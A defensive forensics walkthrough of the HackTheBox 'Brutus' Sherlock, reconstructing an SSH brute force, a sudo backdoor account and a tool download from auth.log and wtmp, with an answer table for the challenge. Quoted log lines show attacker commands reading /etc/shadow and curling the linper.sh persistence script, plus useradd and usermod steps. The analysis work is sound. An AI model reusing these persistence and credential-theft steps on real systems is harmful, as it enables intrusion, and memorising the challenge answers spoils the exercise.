---
title: "HackTheBox — Brutus (Sherlock)"
machine: "Brutus"
image: /machines/brutus.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Easy"
os: "Linux"
date: "2026-12-21"
tags: ["sherlock", "dfir", "linux", "auth.log", "wtmp", "ssh", "brute-force", "persistence", "mitre-attack"]
summary: "A Very Easy retired Sherlock: auth.log and wtmp reconstruct an SSH password brute force from 65.2.161.68 against root, a 37th login session that creates and elevates the cyberjunkie backdoor, and a sudo download of linper.sh."
---

## Overview

**Brutus** is a retired **Very Easy** Sherlock from HackTheBox. It is an offline Linux forensics challenge: the download contains a single `auth.log`, a `wtmp` binary and a small `utmp.py` parser. There is no target host to scan — the whole incident has to be reconstructed from the two artifacts.

The timeline is compact and clean:

```text
65.2.161.68 ── SSH password brute force (06:31:31–06:31:44) ──► root password guessed
  ├─ 06:31:40  transient root auth, session 34 opens and closes in the same second
  └─ 06:32:44  real root login, session 37; wtmp records the terminal at 06:32:45
       ├─ 06:34:18  useradd cyberjunkie (UID 1002)
       ├─ 06:34:26  passwd cyberjunkie
       └─ 06:35:15  usermod -aG sudo cyberjunkie
            │
            ├─ 06:37:24  root session 37 disconnects
            └─ 06:37:34  cyberjunkie logs in from the same attacker IP
                 ├─ 06:37:57  sudo cat /etc/shadow
                 └─ 06:39:38  sudo curl …/montysecurity/linper/main/linper.sh
```

The Sherlock's scenario is a Confluence server compromised through SSH. The log evidence shows the full progression: password guessing, interactive root access, local-account persistence with `sudo` rights, and credential access plus tool download through the backdoor account.

## Answers at a glance

| # | Question | Answer |
|---|---|---|
| 1 | IP address used for the brute force | `65.2.161.68` |
| 2 | Account compromised by the brute force | `root` |
| 3 | UTC login time of the attacker's terminal session (from `wtmp`) | `2024-03-06 06:32:45` |
| 4 | Session number assigned to that attacker session | `37` |
| 5 | New account added for persistence and given higher privileges | `cyberjunkie` |
| 6 | MITRE ATT&CK sub-technique for persistence by creating a new account | `T1136.001` |
| 7 | Time the attacker's first SSH session ended (from `auth.log`) | `2024-03-06 06:37:24` |
| 8 | Full command executed using `sudo` to download a script | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## Artifacts and preparation

The Sherlock archive is `Brutus.zip` (password `hacktheblue`). For chain-of-custody, the artifacts used here hash to:

```text
dd7742375a19b6ccc4323058224460a5220c43d4e9f7565b653bd369b8c46b2d  Brutus.zip
66bdba9ff1688766876deadc19ab5ddb2b0bce6a638bf255586a863260f58b9e  auth.log
dddc32ea65ed9972b0ee9802f95b20d4b6b98c0d5b4930f6d2302f2740458576  wtmp
```

Extract and triage:

```bash
mkdir brutus && cd brutus
7z x -p'hacktheblue' ../Brutus.zip

file auth.log wtmp utmp.py
wc -l auth.log
```

`utmp.py` reads the fixed-size Linux `utmp` records from `wtmp` and prints them as TSV. It formats timestamps with `time.localtime()`, so the output follows the workstation timezone. Set `TZ=UTC` explicitly before parsing — otherwise a machine in BRT (UTC−3) prints `03:32:45` instead of the UTC answer:

```bash
TZ=UTC python3 utmp.py wtmp | tee wtmp_utc.tsv
```

Useful columns are `type`, `pid`, `line`, `user`, `host` and `sec` (the timestamp).

## 1. Brute force and initial access (Tasks 1–2)

Count log sources and failures in `auth.log`:

```bash
grep -oE 'from [0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' auth.log | sort | uniq -c | sort -rn
```

```text
    118 from 65.2.161.68
      1 from 203.101.190.9
```

`65.2.161.68` dominates the SSH noise. Its activity starts at **06:31:31** with invalid-user probes and ends with a successful backdoor login at 06:37:34. The brute-force burst contains **48 `Failed password` lines** spread across five usernames:

```bash
grep '65.2.161.68' auth.log | grep 'Failed password' \
  | sed -E 's/.*Failed password for (invalid user )?([^ ]+) from.*/\2/' \
  | sort | uniq -c | sort -rn
```

```text
  12 server_adm
  11 svc_account
  10 admin
   9 backup
   6 root
```

At 06:32:39 sshd even reports that it exited `MaxStartups throttling` after dropping 21 connections — a clear signature of parallel password guessing. Among those failures, two root authentications succeed from the same IP:

```bash
grep '65.2.161.68' auth.log | grep 'Accepted password'
```

```text
Mar  6 06:31:40 … sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
Mar  6 06:32:44 … sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:37:34 … sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2
```

Only one legitimate-looking baseline login comes from another address (`203.101.190.9` at 06:19:54); every malicious event in the incident window belongs to **65.2.161.68**.

- **Task 1 — attacker IP:** `65.2.161.68`
- **Task 2 — compromised account:** `root`

The 06:31:40 root hit is a transient authentication: `pam_unix` opens session **34**, then the same `sshd[2411]` disconnects and closes session 34 within the same second. It shows the password was already guessed while the spray was still running. The attacker reconnected two minutes later for the actual interactive session.

## 2. The interactive root session (Tasks 3–4)

At 06:32:44 the attacker authenticates again as root, this time from port 53184. `auth.log` records the PAM session and the logind session number:

```text
Mar  6 06:32:44 … sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:32:44 … sshd[2491]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)
Mar  6 06:32:44 … systemd-logind[411]: New session 37 of user root.
```

Now correlate with `wtmp`. Filtering the UTC parse for the attacker IP or the two relevant users gives:

```bash
TZ=UTC python3 utmp.py wtmp | grep -E '65\.2\.161\.68'
```

```text
"USER" "2549" "pts/1" … "root"        "65.2.161.68" … "2024/03/06 06:32:45" … "65.2.161.68"
"USER" "2667" "pts/1" … "cyberjunkie" "65.2.161.68" … "2024/03/06 06:37:35" … "65.2.161.68"
```

`wtmp` assigns the terminal login one second after SSH authentication: **2024-03-06 06:32:45** on `pts/1` as `root` from `65.2.161.68`. That is the manual terminal session the question asks for — not the authentication time 06:32:44 and not the transient session 34.

- **Task 3 — terminal session login time (UTC):** `2024-03-06 06:32:45`
- **Task 4 — session number:** `37` (`New session 37 of user root`)

## 3. Persistence through a new sudo-capable account (Tasks 5–6)

While still inside root's session 37, the attacker creates a second local identity. `auth.log` captures each account-management step:

```text
Mar  6 06:34:18 … groupadd[2586]: new group: name=cyberjunkie, GID=1002
Mar  6 06:34:18 … useradd[2592]: new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash, from=/dev/pts/1
Mar  6 06:34:26 … passwd[2603]: pam_unix(passwd:chauthtok): password changed for cyberjunkie
Mar  6 06:34:31 … chfn[2605]: changed user 'cyberjunkie' information
Mar  6 06:35:15 … usermod[2628]: add 'cyberjunkie' to group 'sudo'
Mar  6 06:35:15 … usermod[2628]: add 'cyberjunkie' to shadow group 'sudo'
```

The `from=/dev/pts/1` field ties the `useradd` directly to the attacker's interactive root terminal. The new account is `cyberjunkie` (UID/GID 1002, Bash shell, home under `/home`), receives a password, and is added to the privileged `sudo` group within a minute.

- **Task 5 — persistence account:** `cyberjunkie`

MITRE ATT&CK maps creating a local account for persistence to **T1136.001 — Create Account: Local Account** (parent T1136, Create Account). Adding the account to `sudo` is the privilege-escalation/persistence multiplier here: the attacker does not need to keep using root's password.

- **Task 6 — ATT&CK sub-technique:** `T1136.001`

## 4. Session teardown, backdoor login and tool download (Tasks 7–8)

The attacker exits the root session at 06:37:24:

```text
Mar  6 06:37:24 … sshd[2491]: Received disconnect from 65.2.161.68 port 53184:11: disconnected by user
Mar  6 06:37:24 … sshd[2491]: Disconnected from user root 65.2.161.68 port 53184
Mar  6 06:37:24 … sshd[2491]: pam_unix(sshd:session): session closed for user root
Mar  6 06:37:24 … systemd-logind[411]: Session 37 logged out. Waiting for processes to exit.
Mar  6 06:37:24 … systemd-logind[411]: Removed session 37.
```

This is the end of the attacker's first real SSH session (sshd PID 2491, logind session 37). The one-second session 34 was only a transient authentication artefact during the brute force.

- **Task 7 — first SSH session end (UTC):** `2024-03-06 06:37:24`

Ten seconds later the attacker returns using the newly created backdoor account:

```text
Mar  6 06:37:34 … sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2
Mar  6 06:37:34 … systemd-logind[411]: New session 49 of user cyberjunkie.
```

The `sudo` entries from `cyberjunkie` are the clearest command-execution evidence in the log:

```bash
grep -n 'sudo:' auth.log
```

```text
364:Mar  6 06:37:57 … sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
375:Mar  6 06:39:38 … sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

First the backdoor account reads `/etc/shadow` as root — credential access. Then it uses root's privileges to fetch `linper.sh` from the `montysecurity/linper` GitHub repository, an ingress-tool-transfer step (T1105). The command field in the `sudo` log is:

```text
/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

- **Task 8 — full command executed with sudo:** `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

## Defensive takeaways

- **Disable SSH password authentication for root** and, preferably, for all accounts. The initial access here is a successful online password guess against `root` followed by direct privileged login.
- **Alert on failed-login bursts from a single source**, especially when `sshd` also logs `MaxStartups throttling`. The attacker's 48 failed passwords all landed inside roughly 14 seconds.
- **Treat successful logins from the brute-force source as compromised.** The two `Accepted password for root` events from `65.2.161.68` are the pivot from guessing to access.
- **Monitor account creation and sudo-group changes.** `useradd`, `passwd`, `usermod -aG sudo` and `groupadd` audit records provide the entire persistence story. A new UID followed immediately by a `sudo` group add should page the on-call analyst.
- **Use `sudo`'s `COMMAND=` field as telemetry.** It recorded both `cat /etc/shadow` and the exact `curl` URL, giving responders the script source to retrieve and inspect.
- **Correlate `auth.log` with `wtmp` and `systemd-logind`.** Authentication time, terminal login time and logind session numbers differ; the session ID is the reliable join key across those records.
- **Containment for this incident:** remove `cyberjunkie` and its sudo rights, rotate the root password and any credentials exposed by `/etc/shadow`, disable root password SSH, review the host for persistence installed by `linper.sh`, and block or audit the attacker IP `65.2.161.68`.

## References

- HackTheBox Sherlock — Brutus: <https://app.hackthebox.com/sherlocks/Brutus>
- MITRE ATT&CK — T1136.001 Create Account: Local Account: <https://attack.mitre.org/techniques/T1136/001/>
- MITRE ATT&CK — T1110.001 Password Guessing: <https://attack.mitre.org/techniques/T1110/001/>
- MITRE ATT&CK — T1105 Ingress Tool Transfer: <https://attack.mitre.org/techniques/T1105/>
